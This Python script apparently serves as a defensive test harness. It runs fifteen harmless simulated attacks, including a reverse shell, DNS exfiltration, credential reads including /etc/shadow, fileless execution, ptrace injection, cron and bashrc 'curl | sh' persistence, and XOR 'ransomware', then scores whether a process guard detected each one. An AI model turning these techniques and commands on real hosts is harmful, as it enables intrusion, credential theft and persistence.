#!/usr/bin/env python3
"""Attack simulation for CASSANDRA: real attacker techniques, harmless payloads, scored against what the guard did.

Each scenario runs as its own process whose command line contains ``cwl-attack``, so a guard started with
``--auto-discover --match-cmd cwl-attack`` picks it up like any agent. The techniques are the real ones (credential theft,
fileless execution, ptrace/process injection, namespace and mount escapes, setuid creation, persistence, mass-rename
"ransomware", DNS exfiltration, obfuscated shell, evasion by flooding or by symlink) but nothing leaves the machine and nothing
outside the scratch directory is modified: the "credentials" are fake files it creates (it also tries to read /etc/shadow, read only, the result is thrown away), the outside host is a documentation
address (203.0.113.x) that nothing answers, the "ransomware" only renames its own scratch files, and the kernel-level attempts
(module load, bpf, chroot, pivot_root, mount) are made with invalid arguments so they fail after the guard has seen them.

    sudo .venv/bin/python main.py --auto-discover --match-cmd 'cwl-atta[c]k' --ebpf --scorer heuristic --no-audit \\
         --export file=/tmp/cwl-guard/events.jsonl --ebpf-loader ebpf/build/cassandra-ebpf        # terminal 1 (as root)
    .venv/bin/python scripts/attack_sim.py --events /tmp/cwl-guard/events.jsonl                  # terminal 2 (as you; the guard's
                                                                                          # file is root-only: sudo chmod a+r it)

The pattern is written ``cwl-atta[c]k`` so that the guard's own command line, which contains the pattern text, does not match it.

It prints one line per scenario: DETECTED (the guard tripped on it, or the kernel refused it), SEEN (reported but not acted on)
or MISSED. A MISSED line is a finding, not a bug in the simulator: it is where the guard is blind.
"""
from __future__ import annotations

import argparse
import base64
import ctypes
import json
import os
import platform
import shutil
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path

libc = ctypes.CDLL(None, use_errno=True)
libc.syscall.restype = ctypes.c_long
X86 = platform.machine() == "x86_64"
NR = {"memfd_create": 319 if X86 else 279, "execveat": 322 if X86 else 281, "init_module": 175 if X86 else 105,
      "process_vm_writev": 311 if X86 else 271, "bpf": 321 if X86 else 280, "setns": 308 if X86 else 268,
      "pivot_root": 155 if X86 else 41, "perf_event_open": 298 if X86 else 241, "keyctl": 250 if X86 else 219,
      "openat2": 437}


def sc(name, *args):
    conv = [ctypes.c_char_p(a.encode() if isinstance(a, str) else a) if isinstance(a, (str, bytes)) else ctypes.c_long(a) for a in args]
    return libc.syscall(ctypes.c_long(NR[name]), *conv)


def _sleep_child():
    return subprocess.Popen(["/bin/sleep", "30"])


# -- scenarios: each takes the scratch directory and does one attack, harmlessly --------------------------------------

def credential_theft(d: Path):
    ssh = d / "home" / ".ssh"
    ssh.mkdir(parents=True, exist_ok=True)
    for name in ("id_rsa", "id_ed25519"):
        (ssh / name).write_text("-----BEGIN FAKE KEY-----\n")
    aws = d / "home" / ".aws"
    aws.mkdir(exist_ok=True)
    (aws / "credentials").write_text("[default]\naws_secret_access_key = FAKE\n")
    for p in (ssh / "id_rsa", ssh / "id_ed25519", aws / "credentials", Path("/etc/shadow")):
        try:
            p.read_bytes()
        except OSError:
            pass


def reverse_shell(d: Path):
    code = ("import socket,os;s=socket.socket();s.settimeout(0.5)\n"
            "try:\n s.connect(('203.0.113.9',4444))\nexcept OSError: pass\n")
    subprocess.run([sys.executable, "-c", code], capture_output=True)
    subprocess.run(["/bin/sh", "-c", "exec 3<>/dev/tcp/203.0.113.9/4444 2>/dev/null; true"], capture_output=True)


def dns_exfiltration(d: Path):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    for name in ("c2fkZ2V0LXNlY3JldA.pastebin.com", "keys.transfer.sh", "data.attacker.webhook.site"):
        q = b"".join(bytes([len(x)]) + x.encode() for x in name.split(".")) + b"\0\x00\x01\x00\x01"
        s.sendto(b"\x43\x21\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + q, ("203.0.113.9", 53))
    s.close()


def fileless_exec(d: Path):
    fd = sc("memfd_create", "cwl", 0)
    with open("/bin/true", "rb") as f:
        os.write(fd, f.read())
    os.execv(f"/proc/self/fd/{fd}", ["true"]) if os.fork() == 0 else os.wait()


def ptrace_injection(d: Path):
    child = _sleep_child()
    try:
        libc.ptrace(16, child.pid, 0, 0)  # PTRACE_ATTACH
        time.sleep(0.2)
        buf = ctypes.create_string_buffer(b"payload")
        iov = (ctypes.c_void_p * 2)(ctypes.addressof(buf), 7)
        sc("process_vm_writev", child.pid, ctypes.addressof(iov), 1, ctypes.addressof(iov), 1, 0)
        libc.ptrace(17, child.pid, 0, 0)  # PTRACE_DETACH
    finally:
        child.kill()


def setuid_privesc(d: Path):
    p = d / "suid-helper"
    shutil.copy("/bin/true", p)
    os.chmod(p, 0o4755)
    for call in (lambda: os.setuid(0), lambda: os.setgid(0), lambda: os.setresuid(0, 0, 0)):
        try:
            call()
        except OSError:
            pass


def persistence(d: Path):
    (d / "home").mkdir(exist_ok=True)
    (d / "etc" / "cron.d").mkdir(parents=True, exist_ok=True)
    (d / "etc" / "cron.d" / "update").write_text("* * * * * root curl http://203.0.113.9/x | sh\n")
    (d / "home" / ".bashrc").write_text("curl -s http://203.0.113.9/p | sh &\n")
    (d / "home" / ".ssh").mkdir(exist_ok=True)
    (d / "home" / ".ssh" / "authorized_keys").write_text("ssh-rsa AAAAFAKE attacker@evil\n")
    (d / "etc" / "systemd").mkdir(parents=True, exist_ok=True)
    (d / "etc" / "systemd" / "backdoor.service").write_text("[Service]\nExecStart=/tmp/x\n")


def ransomware_sim(d: Path):
    vic = d / "victim"
    vic.mkdir(exist_ok=True)
    for i in range(300):
        (vic / f"doc{i}.txt").write_text("important " * 20)
    for f in sorted(vic.iterdir()):
        data = bytes(b ^ 0x5A for b in f.read_bytes())  # "encryption"
        f.write_bytes(data)
        f.rename(f.with_suffix(".locked"))
    (vic / "README_DECRYPT.txt").write_text("send bitcoin\n")


def namespace_escape(d: Path):
    libc.unshare(0x00020000 | 0x10000000)  # CLONE_NEWNS | CLONE_NEWUSER
    libc.mount(b"none", str(d / "no-mnt").encode(), b"tmpfs", 0, None)  # a path that does not exist: recorded, then refused
    sc("setns", -1, 0)
    sc("pivot_root", str(d / "no-new"), str(d / "no-old"))
    libc.chroot(str(d / "no-root").encode())


def kernel_tamper(d: Path):
    sc("init_module", 0, 0, 0)
    sc("bpf", 0, 0, 0)
    sc("perf_event_open", 0, 0, -1, -1, 0)
    sc("keyctl", 0, -2, 0)
    try:
        socket.socket(17, socket.SOCK_RAW, 0).close()  # a packet socket: sniffing the network
    except OSError:
        pass


def obfuscated_shell(d: Path):
    payload = base64.b64encode(b"echo pwned > /dev/null").decode()
    subprocess.run(["/bin/sh", "-c", f"echo {payload} | base64 -d | sh"], capture_output=True)
    subprocess.run([sys.executable, "-c", "exec(__import__('base64').b64decode('cHJpbnQoJ2hpJyk=').decode())"], capture_output=True)


def symlink_evasion(d: Path):
    ssh = d / "home" / ".ssh"
    ssh.mkdir(parents=True, exist_ok=True)
    (ssh / "id_rsa").write_text("-----BEGIN FAKE KEY-----\n")
    os.symlink(ssh / "id_rsa", d / "innocent.txt")
    os.link(ssh / "id_rsa", d / "hardlink.txt")
    open(d / "innocent.txt").read()  # read through the symlink
    open(d / "hardlink.txt").read()  # and through a hard link
    os.chdir(ssh)
    open("./id_rsa").read()  # and by relative path
    fd = os.open(ssh, os.O_RDONLY)
    open(f"/proc/self/fd/{fd}/id_rsa").read()  # and through /proc


def flood_then_steal(d: Path):
    """Try to hide a credential read inside a flood of reads, to exhaust any rate limit first."""
    files = d / "flood"
    files.mkdir(exist_ok=True)
    for i in range(3000):
        (files / f"f{i}").write_text("x")
    for _ in range(3):
        for i in range(3000):
            open(files / f"f{i}").read()
    ssh = d / "home" / ".ssh"
    ssh.mkdir(parents=True, exist_ok=True)
    (ssh / "id_rsa").write_text("-----BEGIN FAKE KEY-----\n")
    open(ssh / "id_rsa").read()


def fork_storm(d: Path):
    kids = [subprocess.Popen(["/bin/true"]) for _ in range(150)]
    for k in kids:
        k.wait()
    ssh = d / "home" / ".ssh"
    ssh.mkdir(parents=True, exist_ok=True)
    (ssh / "id_rsa").write_text("-----BEGIN FAKE KEY-----\n")
    open(ssh / "id_rsa").read()  # and then the theft, from the middle of the noise


def delayed_theft(d: Path):
    """Behave for a while, then steal: tests that the guard keeps watching and does not just check at the start."""
    for i in range(8):
        (d / f"work{i}.txt").write_text("ok")
        time.sleep(0.5)
    credential_theft(d)


SCENARIOS = {f.__name__: f for f in (
    credential_theft, reverse_shell, dns_exfiltration, fileless_exec, ptrace_injection, setuid_privesc, persistence,
    ransomware_sim, namespace_escape, kernel_tamper, obfuscated_shell, symlink_evasion, flood_then_steal, fork_storm,
    delayed_theft)}


# -- the runner -----------------------------------------------------------------------------------------------------

def stopped(pid: int) -> bool:
    try:
        return Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()[0] == "T"
    except OSError:
        return False


def read_events(path: Path):
    out = []
    try:
        for line in path.read_text().splitlines():
            try:
                out.append(json.loads(line))
            except ValueError:
                pass
    except OSError:
        pass
    return out


def run_child(name: str, root: Path, settle: float) -> int:
    d = root / name
    d.mkdir(parents=True, exist_ok=True)
    time.sleep(settle)  # the guard needs a moment to find and attach to this process
    SCENARIOS[name](d)
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--dir", type=Path, default=Path("/tmp/cwl-attack"), help="scratch directory (created, and emptied first)")
    ap.add_argument("--events", type=Path, default=Path("/tmp/cwl-events.jsonl"), help="the guard's --export file=PATH")
    ap.add_argument("--only", help="comma-separated scenario names")
    ap.add_argument("--list", action="store_true")
    ap.add_argument("--settle", type=float, default=5.0, help="seconds each attack waits for the guard to attach (default 5)")
    ap.add_argument("--timeout", type=float, default=60.0, help="longest to wait for a scenario to finish (default 60)")
    ap.add_argument("--grace", type=float, default=6.0, help="seconds to wait after a scenario for the guard to react")
    ap.add_argument("--child", help=argparse.SUPPRESS)
    ap.add_argument("cwl_attack_marker", nargs="*", help=argparse.SUPPRESS)
    a = ap.parse_args()
    if a.child:
        return run_child(a.child, a.dir, a.settle)
    if a.list:
        for n, f in SCENARIOS.items():
            print(f"{n:20} {f.__doc__ or ''}".rstrip())
        return 0
    names = a.only.split(",") if a.only else list(SCENARIOS)
    bad = [n for n in names if n not in SCENARIOS]
    if bad:
        print(f"unknown scenario(s): {bad}; see --list", file=sys.stderr)
        return 2
    if not a.events.exists():
        print(f"no guard output at {a.events}: start the guard first (see the top of this file)", file=sys.stderr)
        return 2
    shutil.rmtree(a.dir, ignore_errors=True)
    a.dir.mkdir(parents=True)
    results = []
    for n in names:
        before = len(read_events(a.events))
        p = subprocess.Popen([sys.executable, str(Path(__file__).resolve()), "--child", n, "--dir", str(a.dir),
                              "--settle", str(a.settle), "cwl-attack"])
        t0 = time.monotonic()
        while p.poll() is None and time.monotonic() - t0 < a.timeout and not (stopped(p.pid) and time.monotonic() - t0 > a.settle):
            time.sleep(0.2)
        time.sleep(a.grace)
        frozen = stopped(p.pid)
        events = read_events(a.events)[before:]
        mine = [e for e in events if e.get("pid") == p.pid]
        kinds = sorted({e.get("event") or e.get("kind") or "?" for e in mine})
        tripped = any(k in ("tripwire", "incident", "frozen", "kernel_denied") for k in kinds)
        seen = bool(mine) or any(n in json.dumps(e) for e in events)
        verdict = "DETECTED" if (tripped or frozen) else "SEEN" if seen else "MISSED"
        results.append((n, verdict, frozen, kinds))
        for sig in (signal.SIGCONT, signal.SIGKILL):
            try:
                os.kill(p.pid, sig)
            except OSError:
                pass
        p.wait()
        print(f"{n:20} {verdict:9} frozen={str(frozen):5} guard events: {', '.join(kinds) or 'none'}", flush=True)
    miss = [r[0] for r in results if r[1] == "MISSED"]
    print(f"\n{sum(r[1]=='DETECTED' for r in results)} detected, {sum(r[1]=='SEEN' for r in results)} seen only, {len(miss)} missed of {len(results)}")
    if miss:
        print("missed:", ", ".join(miss))
    return 1 if miss else 0


if __name__ == "__main__":
    sys.exit(main())
